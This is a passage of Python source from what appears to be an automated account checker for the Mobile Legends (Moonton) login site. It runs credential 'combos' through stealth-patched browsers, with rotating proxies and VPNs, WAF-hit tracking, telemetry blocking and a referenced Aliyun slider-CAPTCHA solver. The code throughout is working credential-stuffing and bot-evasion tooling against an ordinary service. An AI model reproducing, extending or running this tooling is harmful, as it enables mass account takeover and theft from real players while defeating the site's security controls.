        """Dial target through an upstream SOCKS5 (RFC 1928 + RFC 1929) proxy and meter handshake bytes."""
        up_r, up_w = await asyncio.wait_for(asyncio.open_connection(up['host'], up['port']), timeout=12.0)
        try:
            usr = up.get('user') or ''
            pwd = up.get('pass') or ''
            has_creds = bool(usr or pwd)
            greeting = b'\x05\x01\x02' if has_creds else b'\x05\x01\x00'
            up_w.write(greeting)
            await up_w.drain()
            self._add_tx(len(greeting), host_key)

            sel = await asyncio.wait_for(up_r.readexactly(2), timeout=12.0)
            self._add_rx(len(sel), host_key)
            if sel[0] != 5:
                up_w.close()
                return None, None, b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n'
            method = sel[1]
            if method == 0x02:
                if not has_creds:
                    self.upstream_407s = getattr(self, 'upstream_407s', 0) + 1
                    dbg(f"meter upstream SOCKS5 auth required (no creds -> {host_key})")
                    up_w.close()
                    return None, None, b'HTTP/1.1 407 Proxy Authentication Required\r\nConnection: close\r\n\r\n'
                ub = usr.encode('utf-8')
                pb = pwd.encode('utf-8')
                if len(ub) > 255 or len(pb) > 255:
                    raise ValueError("SOCKS5 credentials exceed 255 bytes")
                auth_pkt = b'\x01' + bytes([len(ub)]) + ub + bytes([len(pb)]) + pb
                up_w.write(auth_pkt)
                await up_w.drain()
                self._add_tx(len(auth_pkt), host_key)
                aresp = await asyncio.wait_for(up_r.readexactly(2), timeout=12.0)
                self._add_rx(len(aresp), host_key)
                if aresp[0] != 1 or aresp[1] != 0:
                    self.upstream_407s = getattr(self, 'upstream_407s', 0) + 1
                    dbg(f"meter upstream SOCKS5 auth 407 ({host_key})")
                    up_w.close()
                    return None, None, b'HTTP/1.1 407 Proxy Authentication Required\r\nConnection: close\r\n\r\n'
            elif method == 0xFF:
                self.upstream_407s = getattr(self, 'upstream_407s', 0) + 1
                dbg(f"meter upstream SOCKS5 auth rejected 0xFF ({host_key})")
                up_w.close()
                return None, None, b'HTTP/1.1 407 Proxy Authentication Required\r\nConnection: close\r\n\r\n'
            elif method != 0x00:
                up_w.close()
                return None, None, b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n'

            clean_host = (t_host or '').strip().strip('[]')
            try:
                ip_obj = ipaddress.ip_address(clean_host)
                addr_part = (b'\x01' if ip_obj.version == 4 else b'\x04') + ip_obj.packed
            except ValueError:
                hb = clean_host.encode('idna')
                if not hb or len(hb) > 255:
                    raise ValueError("Invalid target hostname for SOCKS5")
                addr_part = b'\x03' + bytes([len(hb)]) + hb
            req_pkt = b'\x05\x01\x00' + addr_part + struct.pack('!H', int(t_port))
            up_w.write(req_pkt)
            await up_w.drain()
            self._add_tx(len(req_pkt), host_key)

            rep = await asyncio.wait_for(up_r.readexactly(4), timeout=15.0)
            self._add_rx(len(rep), host_key)
            if rep[0] != 5:
                up_w.close()
                return None, None, b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n'
            atyp = rep[3]
            if atyp == 1:
                bnd = await asyncio.wait_for(up_r.readexactly(6), timeout=15.0)
                self._add_rx(len(bnd), host_key)
            elif atyp == 3:
                ln_b = await asyncio.wait_for(up_r.readexactly(1), timeout=15.0)
                self._add_rx(1, host_key)
                bnd = await asyncio.wait_for(up_r.readexactly(ln_b[0] + 2), timeout=15.0)
                self._add_rx(len(bnd), host_key)
            elif atyp == 4:
                bnd = await asyncio.wait_for(up_r.readexactly(18), timeout=15.0)
                self._add_rx(len(bnd), host_key)
            else:
                up_w.close()
                return None, None, b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n'
            if rep[1] != 0:
                up_w.close()
                return None, None, b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n'
            return up_r, up_w, None
        except Exception:
            try:
                up_w.close()
            except Exception:
                pass
            raise

    async def _dial_socks4_upstream(
        self, up: dict, t_host: str, t_port: int, host_key: str
    ) -> tuple[asyncio.StreamReader | None, asyncio.StreamWriter | None, bytes | None]:
        """Dial target through an upstream SOCKS4/4a proxy and meter handshake bytes."""
        up_r, up_w = await asyncio.wait_for(asyncio.open_connection(up['host'], up['port']), timeout=12.0)
        try:
            clean_host = (t_host or '').strip().strip('[]')
            uid_b = (up.get('user') or '').encode('utf-8') + b'\x00'
            ip_obj = None
            try:
                ip_obj = ipaddress.ip_address(clean_host)
            except ValueError:
                pass
            if ip_obj is not None:
                if ip_obj.version != 4:
                    raise ValueError("SOCKS4 does not support IPv6 target")
                pkt = b'\x04\x01' + struct.pack('!H', int(t_port)) + ip_obj.packed + uid_b
            else:
                hb = clean_host.encode('idna')
                if not hb or len(hb) > 255:
                    raise ValueError("Invalid target hostname for SOCKS4a")
                pkt = b'\x04\x01' + struct.pack('!H', int(t_port)) + b'\x00\x00\x00\x01' + uid_b + hb + b'\x00'
            up_w.write(pkt)
            await up_w.drain()
            self._add_tx(len(pkt), host_key)
            rep = await asyncio.wait_for(up_r.readexactly(8), timeout=15.0)
            self._add_rx(len(rep), host_key)
            if rep[0] != 0 or rep[1] != 90:
                up_w.close()
                return None, None, b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n'
            return up_r, up_w, None
        except Exception:
            try:
                up_w.close()
            except Exception:
                pass
            raise

    def _on_client(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        t = asyncio.create_task(self._handle_client(reader, writer))
        self._tasks.add(t)
        t.add_done_callback(self._tasks.discard)

    async def _handle_client(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter, fixed_slot: str = '') -> None:
        up_w: asyncio.StreamWriter | None = None
        slot_u = ''
        try:
            head = await asyncio.wait_for(reader.readuntil(b'\r\n\r\n'), timeout=10.0)
        except Exception:
            try:
                writer.close()
            except Exception:
                pass
            return
        try:
            lines = head.decode('latin-1', errors='replace').split('\r\n')
            req_parts = lines[0].split()
            if len(req_parts) < 3:
                writer.write(b'HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n')
                await writer.drain()
                return
            method, target = req_parts[0].upper(), req_parts[1]
            hdrs = {}
            for ln in lines[1:]:
                if ':' in ln:
                    k, v = ln.split(':', 1)
                    hdrs[k.strip().lower()] = v.strip()
            auth_v = hdrs.get('proxy-authorization', '')
            up = None
            if fixed_slot:
                slot_u = fixed_slot
                up = self._slots.get(fixed_slot)
            elif auth_v.lower().startswith('basic '):
                try:
                    raw_c = base64.b64decode(auth_v.split(None, 1)[1].strip()).decode('utf-8')
                    u_in, p_in = raw_c.split(':', 1)
                    if p_in == self.local_pass:
                        up = self._slots.get(u_in)
                        if up is not None:
                            slot_u = u_in
                except Exception:
                    up = None
            if up is None:
                writer.write(b'HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: Basic realm="meter"\r\nConnection: close\r\n\r\n')
                await writer.drain()
                return
            if method != 'CONNECT':
                writer.write(b'HTTP/1.1 405 Method Not Allowed\r\nConnection: close\r\n\r\n')
                await writer.drain()
                return
            t_host = target
            t_port = 443
            if ':' in target and not target.endswith(']'):
                t_host, p_part = target.rsplit(':', 1)
                try:
                    p_val = int(p_part)
                    if 1 <= p_val <= 65535:
                        t_port = p_val
                except ValueError:
                    pass
            t_host_key = (t_host or '').strip().strip('[]').rstrip('.').lower()
            if (self.enforce_allowlist and (_is_blocked_host_only(t_host_key) or not _is_metered_allowed_host(t_host_key))) or (self.allow_cdn_direct and _is_blocked_host_only(t_host_key)):
                writer.write(b'HTTP/1.1 403 Forbidden\r\nConnection: close\r\n\r\n')
                await writer.drain()
                return
            direct_cdn = False
            up_r = None
            if self.allow_cdn_direct and t_host_key in _METERED_CDN_DIRECT_HOSTS:
                try:
                    up_r, up_w = await asyncio.wait_for(asyncio.open_connection(t_host_key, t_port), timeout=4.0)
                    direct_cdn = True
                except Exception:
                    up_r, up_w = None, None
                    direct_cdn = False
            if not direct_cdn:
                hb_rec = self.host_bytes.get(t_host_key)
                if hb_rec is None:
                    hb_rec = {'tx': 0, 'rx': 0, 'n': 0}
                    self.host_bytes[t_host_key] = hb_rec
                hb_rec['n'] += 1
                if up.get('scheme') in ('socks5', 'socks5h', 'socks4', 'socks4a'):
                    dial_fn = self._dial_socks5_upstream if up.get('scheme') in ('socks5', 'socks5h') else self._dial_socks4_upstream
                    up_r, up_w, err_resp = await dial_fn(up, t_host, t_port, t_host_key)
                    if err_resp is not None:
                        writer.write(err_resp)
                        await writer.drain()
                        return
                    wset = self._slot_writers.setdefault(slot_u, set())
                    wset.add(writer)
                    wset.add(up_w)
                else:
                    up_ssl = ssl.create_default_context() if up.get('scheme') == 'https' else None
                    up_r, up_w = await asyncio.wait_for(asyncio.open_connection(up['host'], up['port'], ssl=up_ssl), timeout=12.0)
                    wset = self._slot_writers.setdefault(slot_u, set())
                    wset.add(writer)
                    wset.add(up_w)
                    c_req = f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n{up['auth_hdr']}Proxy-Connection: keep-alive\r\n\r\n".encode('latin-1')
                    up_w.write(c_req)
                    await up_w.drain()
                    self._add_tx(len(c_req), t_host_key)
                    up_head = await asyncio.wait_for(up_r.readuntil(b'\r\n\r\n'), timeout=15.0)
                    self._add_rx(len(up_head), t_host_key)
                    status_ln = up_head.split(b'\r\n', 1)[0]
                    sp_st = status_ln.split(None, 2)
                    if len(sp_st) < 2 or sp_st[1] != b'200':
                        if len(sp_st) >= 2 and sp_st[1] == b'407':
                            self.upstream_407s = getattr(self, 'upstream_407s', 0) + 1
                            dbg(f"meter upstream CONNECT 407 ({slot_u} -> {t_host_key})")
                        writer.write(status_ln + b'\r\nConnection: close\r\n\r\n')
                        await writer.drain()
                        return
            else:
                wset = self._slot_writers.setdefault(slot_u, set())
                wset.add(writer)
                wset.add(up_w)
            writer.write(b'HTTP/1.1 200 Connection Established\r\n\r\n')
            await writer.drain()

            async def _pump(src: asyncio.StreamReader, dst: asyncio.StreamWriter, is_tx: bool) -> None:
                try:
                    while True:
                        chunk = await asyncio.wait_for(src.read(65536), timeout=180.0)
                        if not chunk:
                            break
                        dst.write(chunk)
                        await dst.drain()
                        if not direct_cdn:
                            if is_tx:
                                self._add_tx(len(chunk), t_host_key)
                            else:
                                self._add_rx(len(chunk), t_host_key)
                except Exception:
                    pass
                finally:
                    try:
                        if dst.can_write_eof():
                            dst.write_eof()
                    except Exception:
                        pass

            t1 = asyncio.create_task(_pump(reader, up_w, True))
            t2 = asyncio.create_task(_pump(up_r, writer, False))
            _, pending = await asyncio.wait({t1, t2}, return_when=asyncio.FIRST_COMPLETED)
            if pending:
                try:
                    await asyncio.wait_for(asyncio.gather(*pending, return_exceptions=True), timeout=2.0)
                except asyncio.TimeoutError:
                    for pt in pending:
                        pt.cancel()
                    await asyncio.gather(*pending, return_exceptions=True)
        except Exception:
            try:
                writer.write(b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n')
                await writer.drain()
            except Exception:
                pass
        finally:
            if slot_u and slot_u in self._slot_writers:
                self._slot_writers[slot_u].discard(writer)
                if up_w is not None:
                    self._slot_writers[slot_u].discard(up_w)
            for w_obj in (up_w, writer):
                if w_obj is not None:
                    try:
                        w_obj.close()
                    except Exception:
                        pass

    async def stop(self) -> None:
        if self._server is not None:
            try:
                self._server.close()
            except Exception:
                pass
            self._server = None
        for b_srv in list(self._bridges.values()):
            with contextlib.suppress(Exception):
                b_srv.close()
        self._bridges.clear()
        for t in list(self._tasks):
            t.cancel()
        if self._tasks:
            await asyncio.gather(*list(self._tasks), return_exceptions=True)
        self._tasks.clear()


_METER_PROXY: _LocalMeteringProxy | None = None
_PROXY_BRIDGE: _LocalMeteringProxy | None = None
_PROXY_BRIDGE_LOCKS: "weakref.WeakKeyDictionary[object, asyncio.Lock]" = weakref.WeakKeyDictionary()

async def _get_proxy_bridge() -> _LocalMeteringProxy:
    global _PROXY_BRIDGE
    if _PROXY_BRIDGE is not None:
        return _PROXY_BRIDGE
    loop = asyncio.get_running_loop()
    lk = _PROXY_BRIDGE_LOCKS.get(loop)
    if lk is None:
        lk = asyncio.Lock()
        _PROXY_BRIDGE_LOCKS[loop] = lk
    async with lk:
        if _PROXY_BRIDGE is None:
            pb = _LocalMeteringProxy(enforce_allowlist=False, allow_cdn_direct=False, track_stats=False)
            await pb.start()
            _PROXY_BRIDGE = pb
    return _PROXY_BRIDGE

def _build_raw_proxy_url(px_conf: dict) -> str:
    """Format a normalized proxy config dict into a full scheme://[user:pass@]host[:port] URL."""
    srv = px_conf.get('server') or ''
    sp = urllib.parse.urlsplit(srv)
    sch = sp.scheme or 'http'
    h_raw = sp.hostname or ''
    h_fmt = f"[{h_raw}]" if ':' in h_raw else h_raw
    port_s = f":{sp.port}" if sp.port else ''
    u = px_conf.get('username') or ''
    p = px_conf.get('password') or ''
    cred = f"{urllib.parse.quote(u, safe='')}:{urllib.parse.quote(p, safe='')}@" if (u or p) else ''
    return f"{sch}://{cred}{h_fmt}{port_s}"

_CDP_BLOCKED_ASSET_URLS = (
    '*.woff2', '*.woff2?*',
    '*.woff', '*.woff?*',
    '*.ttf', '*.ttf?*',
    '*.eot', '*.eot?*',
    '*.map', '*.map?*',
)

_CDP_BLOCKED_BEACON_URLS = (
    '*/favicon.ico*',
    '*api.moba5v5.com*',
    '*akmweb.youngjoygame.com*',
    '*but@3x.png*',
    '*bg@3x.png*',
)

async def _apply_cdp_asset_blocks(page, ctx, enabled: bool | None = None, *, block_beacons: bool = False) -> bool:
    """Block non-essential webfont/sourcemap and/or proxy/VPN beacon/asset URLs via CDP Network.setBlockedURLs (no Fetch interception)."""
    if enabled is None:
        enabled = os.environ.get('UFASPROXY_CDP_BLOCK_FONTS', '0').strip().lower() in ('1', 'true', 'yes', 'on')
    urls: list[str] = []
    if enabled:
        urls.extend(_CDP_BLOCKED_ASSET_URLS)
    if block_beacons:
        urls.extend(_CDP_BLOCKED_BEACON_URLS)
    if not urls or ctx is None or not hasattr(ctx, 'new_cdp_session'):
        return False
    try:
        cdp_s = getattr(page, '_net_cdp', None) or getattr(page, '_doc_cdp', None)
        if cdp_s is None:
            cdp_s = await ctx.new_cdp_session(page)
            page._doc_cdp = cdp_s
        if getattr(page, '_net_cdp', None) is None:
            await cdp_s.send("Network.enable")
        await cdp_s.send("Network.setBlockedURLs", {"urls": urls})
        return True
    except Exception:
        return False

async def _open_cdp_proxy_bridge(px_conf: dict) -> tuple[str, tuple[_LocalMeteringProxy, int, str]]:
    """Return ('http://127.0.0.1:<port>', cleanup_ref) so non-incognito Chrome --proxy-server needs no auth prompt."""
    if _is_metered_slot_url(px_conf) and _METER_PROXY is not None:
        su = px_conf.get('username') or ''
        if su in _METER_PROXY._slots:
            bp = await _METER_PROXY.open_zero_auth_port(su)
            return f"http://127.0.0.1:{bp}", (_METER_PROXY, bp, '')
    raw_up = _build_raw_proxy_url(px_conf)
    pb = await _get_proxy_bridge()
    loc_u = pb.register_slot(raw_up)
    loc_p = parse_proxy(loc_u) or {}
    loc_slot = loc_p.get('username') or ''
    bp = await pb.open_zero_auth_port(loc_slot)
    return f"http://127.0.0.1:{bp}", (pb, bp, loc_slot)
_LOGIN_PAGE_NORM = LOGIN_PAGE.split('?', 1)[0].rstrip('/').lower()

_ROUTE_RE = re.compile(
    r'(\.(png|jpe?g|gif|webp|svg|woff2?|ttf|eot|ico|mp4|mp3|js|css)(\?|$)'
    r'|api\.moba5v5\.com/r|sg-api\.mobilelegends\.com|google-analytics|facebook|doubleclick'
    r'|www\.google\.com|accounts\.google\.com|clients2\.google\.com|googleapis\.com|gstatic\.com'
    r'|gvt[12]\.com|errors\.aliyun\.com|158\.177\.38\.248)',
    re.I,
)

_STATIC_CACHE_NORM_HOSTS = (
    'alicdn.com',
    'mobilelegends.com',
    'akmweb',
    'moontontech',
    'yuanzhanapp.com',
    'aliyun.com',
    'aliapp.org',
)

_DYNAMIC_ASSET_MARKERS = (
    'dynamicjs/',
    'nocaptcha/',
    'initialize',
    'analyze',
    'verify',
    'um.json',
    'accountmtapi',
    'mpass',
    'moba5v5',
    'waf_nc',
    'u_atoken=',
    'u_asig=',
)

_ABORT_EXTS = (
    '.ico', '.map', '.woff', '.woff2', '.ttf', '.eot', '.otf',
    '.mp4', '.webm', '.mp3', '.ogg', '.wav', '.avi', '.mov',
)

def _normalize_static_cache_key(url: str, is_login_html: bool = False) -> str:
    if is_login_html:
        return _LOGIN_PAGE_NORM
    try:
        if '??' not in url:
            sp = urllib.parse.urlsplit(url)
            host = (sp.hostname or '').lower()
            if any(h in host for h in _STATIC_CACHE_NORM_HOSTS):
                return f"{sp.scheme.lower()}://{sp.netloc.lower()}{sp.path}"
    except Exception:
        pass
    return url

def _is_cacheable_static(
    status: int,
    headers: dict,
    body: bytes,
    allow_html: bool = False,
    *,
    allow_json: bool = False,
    allow_image: bool = False,
) -> bool:
    if status != 200 or not body or len(body) > 2 * 1024 * 1024:
        return False
    ct = ''
    acao = ''
    has_cookie = False
    for k, v in headers.items():
        kl = k.lower()
        if kl == 'content-type':
            ct = str(v).lower()
        elif kl == 'access-control-allow-origin':
            acao = str(v).strip()
        elif kl == 'set-cookie':
            has_cookie = True
    if has_cookie and allow_html:
        return False
    if acao and acao.lower().rstrip('/') not in ('*', 'https://mtacc.mobilelegends.com'):
        return False
    if allow_html:
        if len(body) < 1024 or (ct and 'text/html' not in ct):
            return False
        low_b = body.lower()
        if any(bad in low_b for bad in (
            b'waf_nc_block', b'waf_nc_wrapper', b'acw_sc__v2',
            b'access denied', b'you have been blocked', b'aliyun waf',
        )):
            return False
        return b'<html' in low_b[:256] and any(ok_m in low_b for ok_m in (b'id="app"', b'id=app', b'mobilelegends', b'inapp'))
    head = body.lstrip(b'\xef\xbb\xbf \t\r\n')[:32].lower()
    if head.startswith((b'<html', b'<!doctype', b'<script', b'<!--', b'<head', b'<body')):
        return False
    if allow_image:
        if ct and 'image/' not in ct:
            return False
        return len(body) <= 512 * 1024
    if allow_json:
        if 'text/html' in ct:
            return False
        if ct and not any(t in ct for t in ('json', 'text/plain')):
            return False
        return len(body) <= 512 * 1024 and head[:1] in (b'{', b'[')
    if 'text/html' in ct or 'application/json' in ct:
        return False
    if ct and not any(t in ct for t in ('javascript', 'ecmascript', 'css', 'wasm')):
        return False
    return True

async def _safe_continue(route):
    try:
        await route.continue_()
    except Exception:
        pass

async def _route_filter(route):
    """Abort heavy/telemetry assets and serve static SPA HTML/JS/CSS/JSON/sprite bundles from RAM cache."""
    r = route.request
    url = r.url
    low = (url or '').lower()
    try:
        if low.startswith(('data:', 'blob:', 'about:')):
            return await _safe_continue(route)
        rtype = r.resource_type
        path = url.split("?", 1)[0].rstrip("/").lower()
        if (
            rtype in ("media", "font", "manifest", "ping", "cspviolationreport", "websocket", "eventsource")
            or _is_blocked_url(low)
            or path.endswith(_ABORT_EXTS)
        ):
            return await route.abort()
        if rtype == "image" and not any(k in low for k in ("aliyun", "alicdn", "aliapp")):
            return await route.abort()
        if r.method != "GET":
            return await _safe_continue(route)
        try:
            host = (urllib.parse.urlsplit(low).hostname or '').lower()
        except Exception:
            host = ''
        is_login_html = (r.method == "GET" and path == _LOGIN_PAGE_NORM)
        has_dyn_marker = any(k in low for k in _DYNAMIC_ASSET_MARKERS)
        is_static_js_css = (
            r.method == "GET"
            and path.endswith((".js", ".css", ".wasm"))
            and not has_dyn_marker
        )
        is_static_json = (
            r.method == "GET"
            and path.endswith(".json")
            and not has_dyn_marker
            and any(h in host for h in ('alicdn.com', 'mobilelegends.com', 'akmweb', 'moontontech', 'yuanzhanapp.com'))
        )
        is_static_img = (
            r.method == "GET"
            and rtype == "image"
            and path.endswith((".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg"))
            and 'alicdn.com' in host
            and not has_dyn_marker
        )
        if is_login_html or is_static_js_css or is_static_json or is_static_img:
            cache_key = _normalize_static_cache_key(url, is_login_html=is_login_html)
            if cache_key in _STATIC_CACHE:
                st, hdrs, body = _STATIC_CACHE[cache_key]
                return await route.fulfill(status=st, headers=hdrs, body=body)
            if not is_login_html and cache_key in _UNCACHEABLE_URLS:
                return await _safe_continue(route)
            if len(_CACHE_LOCKS) >= 384:
                for k in list(_CACHE_LOCKS.keys()):
                    lk = _CACHE_LOCKS[k]
                    if k not in _STATIC_CACHE and not lk.locked() and not getattr(lk, '_waiters', None):
                        _CACHE_LOCKS.pop(k, None)
                        if len(_CACHE_LOCKS) < 280:
                            break
            if cache_key not in _CACHE_LOCKS and len(_CACHE_LOCKS) >= 384:
                return await _safe_continue(route)
            lock = _CACHE_LOCKS.setdefault(cache_key, asyncio.Lock())
            async with lock:
                if cache_key in _STATIC_CACHE:
                    st, hdrs, body = _STATIC_CACHE[cache_key]
                    return await route.fulfill(status=st, headers=hdrs, body=body)
                if not is_login_html and cache_key in _UNCACHEABLE_URLS:
                    return await _safe_continue(route)
                try:
                    resp = await asyncio.wait_for(route.fetch(timeout=8000), timeout=9.0)
                    if resp.status == 407:
                        return await route.abort()
                    body = await asyncio.wait_for(resp.body(), timeout=5.0)
                except Exception:
                    return await _safe_continue(route)
                live_hdrs = {k: v for k, v in resp.headers.items() if k.lower() not in ('content-encoding', 'content-length', 'transfer-encoding')}
                cache_hdrs = {k: v for k, v in live_hdrs.items() if k.lower() != 'set-cookie'}
                if body and _METER_PROXY is None:
                    cl = resp.headers.get('content-length')
                    ce = (resp.headers.get('content-encoding') or '').lower()
                    wire_sz = int(cl) if (cl and str(cl).isdigit()) else (max(256, len(body) // 3) if ce else len(body))
                    stats['bytes_used'] += wire_sz + 450
                if _is_cacheable_static(
                    resp.status, resp.headers, body,
                    allow_html=is_login_html, allow_json=is_static_json, allow_image=is_static_img,
                ):
                    if len(_STATIC_CACHE) >= 320:
                        _STATIC_CACHE.pop(next(iter(_STATIC_CACHE)), None)
                    _STATIC_CACHE[cache_key] = (resp.status, cache_hdrs, body)
                    global _CACHE_DIRTY
                    _CACHE_DIRTY += 1
                    _schedule_static_cache_save()
                elif not is_login_html:
                    if len(_UNCACHEABLE_URLS) >= _UNCACHEABLE_MAX:
                        _UNCACHEABLE_URLS.pop()
                    _UNCACHEABLE_URLS.add(cache_key)
                if resp.status >= 400 and not is_login_html:
                    return await route.abort()
                return await route.fulfill(status=resp.status, headers=live_hdrs, body=body)
        return await _safe_continue(route)
    except Exception:
        await _safe_continue(route)

def _proxy_key(proxy: dict | None) -> tuple[str, str]:
    """Normalize proxy lookup key to (server, username or '')."""
    return ((proxy or {}).get('server', ''), (proxy or {}).get('username') or '')


def _should_rotate_waf_ctx(did_vpn: bool, hard_waf: bool, ctx_waf_hits: int, acct_retries: int, pool_len: int, is_f001: bool = False, hit_lim_override: int = 0) -> bool:
    """Rotate context on VPN rotation, consecutive/hard IP WAF, or repeated non-F001 retries."""
    hit_lim = hit_lim_override if hit_lim_override > 0 else (4 if is_f001 else 2)
    return bool(
        did_vpn
        or hard_waf
        or ctx_waf_hits >= hit_lim
        or (not is_f001 and acct_retries >= 3)
    )


def _classify_retry_policy(kind: str, err_msg: str, res_data: dict | None = None) -> tuple[str, int, bool]:
    """Return (bucket_prefix, max_retries, should_requeue) separating transport ('__px:', cap 12) from WAF/timeout (cap 8) and unknown (cap 4)."""
    rd = res_data or {}
    em = str(err_msg or '')
    el = em.lower()
    if kind in ('WAF', 'RATE'):
        return '', 8, True
    if (
        rd.get('proxy_407')
        or em in ('PROXY_HTTP_ERR', '407_TRAFFIC_EXHAUSTED')
        or any(k in el for k in ('tunnel', 'proxy', 'socks', 'connection_failed', 'timed_out', 'connection closed', 'target closed'))
    ):
        return '__px:', 12, True
    if em == 'timeout_waiting_response' or 'timeout' in el:
        return '', 8, True
    if any(k in el for k in ('err_', 'reset', 'refused', 'aborted', 'connection')):
        return '__px:', 12, True
    return '', 4, False


def _next_err_recheck_count(err_map: dict[str, tuple[str, str]], done_set: set[str], err_retry_pass: int, prev_recheck_n: int, max_passes: int = 3) -> int:
    """Return number of items to recheck when pass < max_passes and errors decreased, else 0."""
    if err_retry_pass >= max_passes or not err_map:
        return 0
    cand_n = sum(1 for k in err_map if k not in done_set)
    if cand_n <= 0:
        return 0
    if err_retry_pass > 0 and cand_n >= prev_recheck_n:
        return 0
    return cand_n


def _needs_browser_drag_lock(shared_browser: bool, n_tabs: int, cdp_per_worker: bool = False) -> tuple[bool, bool]:
    """Return (use_mouse_lock, bring_front): WinGUI shares OS desktop focus so it always serializes bring_front; isolated Linux Xvfb 1-tab skips it."""
    if _PLAT.get('is_termux_native') or (_PLAT.get('is_android') and not _USING_PATCHRIGHT):
        return False, False
    if HEADLESS and not _USING_STEALTH_PATCH:
        return False, False
    if _PLAT.get('is_win') and cdp_per_worker and (_USING_STEALTH_PATCH or not HEADLESS):
        return True, True
    if cdp_per_worker and int(n_tabs) <= 1:
        return True, False
    return True, bool(shared_browser or n_tabs > 1)


# ── Worker Task Loop with Proxy & WAF Isolation ─────────────────────────────
WAVE_REFRESH_EVERY = 1000
_CTX_WAF_DECAY_OK_STREAK = 5

def _decay_ctx_waf_hits(ctx_waf_hits: int, ctx_ok_streak: int, threshold: int = _CTX_WAF_DECAY_OK_STREAK) -> tuple[int, int]:
    """Increment consecutive OK streak and decay ctx_waf_hits by 1 every `threshold` clean responses."""
    ok_n = max(0, int(ctx_ok_streak)) + 1
    hits = max(0, int(ctx_waf_hits))
    thr = max(1, int(threshold))
    if hits > 0 and ok_n >= thr:
        return hits - 1, 0
    return hits, ok_n

async def run_worker(wid: int, combos: list, combo_q: asyncio.Queue,
                     browser, dm, base_proxy_info=None, proxy_pool=None,
                     ensure_browser=None, browser_state=None, acct_retries=None,
                     wave_limit: int = 0, wave_idx: int = 0, vpn_coord=None,
                     valid_lookup_q: asyncio.Queue | None = None,
                     tabs_per_ctx: int = 0, shared_browser: bool = True,
                     err_retry_map: dict | None = None,
                     cdp_non_incognito: bool = False):
    """
    1/2/3-tab worker per browser context with Direct Vue Bridge + Aliyun slider solver.
    """
    if wave_limit and _checked_plus_pending() >= wave_limit:
        return
    pool             = proxy_pool or ([base_proxy_info] if base_proxy_info else [])
    is_metered_slot  = bool(
        _is_metered_slot_url(base_proxy_info)
        or (not base_proxy_info and pool and all(_is_metered_slot_url(p) for p in pool))
    )
    _req_tabs        = int(tabs_per_ctx or (2 if TWO_TAB else 1))
    n_tabs           = max(1, min(6, _req_tabs))
    ctx              = None
    owned_cdp_b      = None
    owned_bridge_ref = None
    _use_cdp_def     = bool(cdp_non_incognito)
    worker_cache_dir = tempfile.mkdtemp(prefix=f"obv_cache_{os.getpid()}_{wid}_") if _use_cdp_def else ''
    pages: list      = [None] * n_tabs
    cur_browser      = browser
    pool_idx         = (wid + wave_idx * 7) % max(len(pool), 1)
    cur_proxy_info   = pool[pool_idx] if pool else None
    held_proxy_srv   = ''
    rot_user_info    = None
    worker_epoch     = 0
    ctx_vpn_epoch    = 0
    slider_cleared   = False
    ctx_counted      = False
    ctx_count        = 0
    _last_ctx_err    = ''
    _acct_retries    = acct_retries if acct_retries is not None else {}

    async def _cleanup_page(p, close_page: bool = False):
        if p is None:
            return
        for attr in ('_net_cdp', '_touch_cdp', '_mouse_cdp', '_doc_cdp'):
            cdp_s = getattr(p, attr, None)
            if cdp_s is not None:
                try:
                    await asyncio.wait_for(cdp_s.detach(), timeout=2.0)
                except Exception:
                    pass
                setattr(p, attr, None)
        try:
            await asyncio.wait_for(p.unroute_all(behavior='ignoreErrors'), timeout=2.0)
        except Exception:
            pass
        if close_page:
            try:
                await asyncio.wait_for(p.close(), timeout=2.0)
            except Exception:
                pass

    async def _close_ctx():
        nonlocal ctx, owned_cdp_b, owned_bridge_ref, slider_cleared, ctx_counted, held_proxy_srv, ctx_waf_hits, ctx_ok_streak
        try:
            for ti in range(len(pages) - 1, -1, -1):
                await _cleanup_page(pages[ti], close_page=False)
                pages[ti] = None
            if ctx:
                try:
                    if hasattr(ctx, 'unroute_all'):
                        await asyncio.wait_for(ctx.unroute_all(behavior='ignoreErrors'), timeout=2.0)
                except Exception:
                    pass
                if owned_cdp_b is None:
                    try:
                        await asyncio.wait_for(ctx.close(), timeout=5.0)
                    except Exception:
                        pass
            if owned_cdp_b is not None:
                try:
                    await _close_cdp_browser(owned_cdp_b)
                except Exception:
                    pass
                # Snapshot only after Chrome exits cleanly so Windows Cache_Data locks are released.
                if worker_cache_dir and (slider_cleared or stats.get('checked', 0) > 0):
                    await _run_daemon_blocking(_save_http_cache_seed, worker_cache_dir, timeout_s=4.0)
            if owned_bridge_ref is not None:
                try:
                    _pb_obj, _pb_port, _pb_slot = owned_bridge_ref
                    _pb_obj.close_zero_auth_port(_pb_port, remove_slot_user=_pb_slot)
                except Exception:
                    pass
        finally:
            ctx = None
            owned_cdp_b = None
            owned_bridge_ref = None
            for ti in range(len(pages)):
                pages[ti] = None
            slider_cleared = False
            ctx_waf_hits = 0
            ctx_ok_streak = 0
            if held_proxy_srv:
                _PROXY_LOAD[held_proxy_srv] = max(0, _PROXY_LOAD.get(held_proxy_srv, 0) - 1)
                if isinstance(held_proxy_srv, tuple):
                    _PROXY_LOAD[held_proxy_srv[0]] = max(0, _PROXY_LOAD.get(held_proxy_srv[0], 0) - 1)
                held_proxy_srv = ''
            if ctx_counted and browser_state is not None:
                ctx_counted = False
                browser_state['active'] = max(0, browser_state['active'] - 1)
                if browser_state['active'] == 0:
                    browser_state['zero_evt'].set()

    def _can_hotswap_cdp(force_respawn: bool = False) -> bool:
        # Allow warm CDP reuse when local proxy bridge is owned so update_slot closes stale tunnels cleanly.
        if (not _use_cdp_def) or force_respawn:
            return False
        if ctx_count >= 60:
            return False
        if browser_state is not None and browser_state.get('force_recycle'):
            return False
        if owned_cdp_b is None or ctx is None or pages[0] is None:
            return False
        try:
            if hasattr(owned_cdp_b, 'is_connected') and not owned_cdp_b.is_connected():
